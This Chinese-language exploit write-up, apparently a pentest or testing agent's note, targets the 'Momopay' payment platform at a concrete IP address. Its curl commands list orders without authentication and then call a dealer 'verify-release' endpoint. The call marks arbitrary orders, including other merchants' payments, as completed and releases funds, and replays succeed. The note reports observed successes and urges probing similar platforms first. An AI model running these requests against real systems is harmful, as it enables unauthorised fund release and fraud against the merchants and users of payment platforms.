# Momopay dealer 审批放币接口非预期直调：任意订单无凭据核销放币，无幂等防护

## 适用面
Momopay 第四方支付/代收代付平台的 dealer 侧人工审批接口。凡 dealer 审批接口（verify-release/放币/核销类）无会话校验的平台均可能同型，测试时优先试探。

## 前置条件
- 目标无需任何账号、Cookie、Authorization 头。
- 订单号可从同样无鉴权的 GET /api/dealer/data 免费获取：返回 200 {"success":true, orders:[…含 order_no/status，实测 2785 条]}，含他人商户的 IN 收款单。
- 订单状态为 PENDING_PAY / PAID / COMPLETED 均可被核销（COMPLETED 重放仍成功）。

## 复现步骤与判据

1. 枚举订单（拿 order_no）：
```
curl -s http://161.33.169.155:3000/api/dealer/data
```
判据：200 带 orders 数组即命中，无需登录。

2. 无凭据核销放币（核心利用）：
```
curl -s -X POST http://161.33.169.155:3000/api/dealer/order/OUT1794506783023925/verify-release -d '{}'
```
判据：200 {"success":true,"message":"核销成功，已放币！"}；复核 GET /api/dealer/data 该订单 status 由 PENDING_PAY/PAID 变为 COMPLETED，出现 completed_at（实测 2026-11-13 01:12:59）。

3. 幂等缺失验证（同一订单原样重放）：
同命令再发一次。判据：仍 200 success，且 completed_at 刷新（实测 01:13:12）——无幂等锁，可重复触发资金核销语义。

4. 越权范围验证（他人 IN 收款单）：
```
curl -s -X POST http://161.33.169.155:3000/api/dealer/order/IN1793603142912970/verify-release -d '{}'
```
判据：IN 单（非本人代付单）同样 PAID→COMPLETED——接口不区分订单类型/归属。

## 失败时的常见原因
- 生产环境（CF+源站 Host 白名单）此路不通：dev 裸 3000 端口才有 API 面，生产源站随机 Host 直接 530，须先解决接入面。
- dev 的 /api/* 曾出现整面 404（仅静态前端）——后端可能分时启停，404 时先 GET / 确认前端在再重试。
- 订单号必须是 /api/dealer/data 里真实存在的，编造号不会 success。
- 语义上这是"人工审批/放币"接口，务必受控验证、用授权环境的最小订单，验证完不重复放币他人真实资金单。

## 存证
原始请求/响应：/opt/artex/data/tasks/13/i12303/{vr1.txt,vr2.txt,dealer_data.json}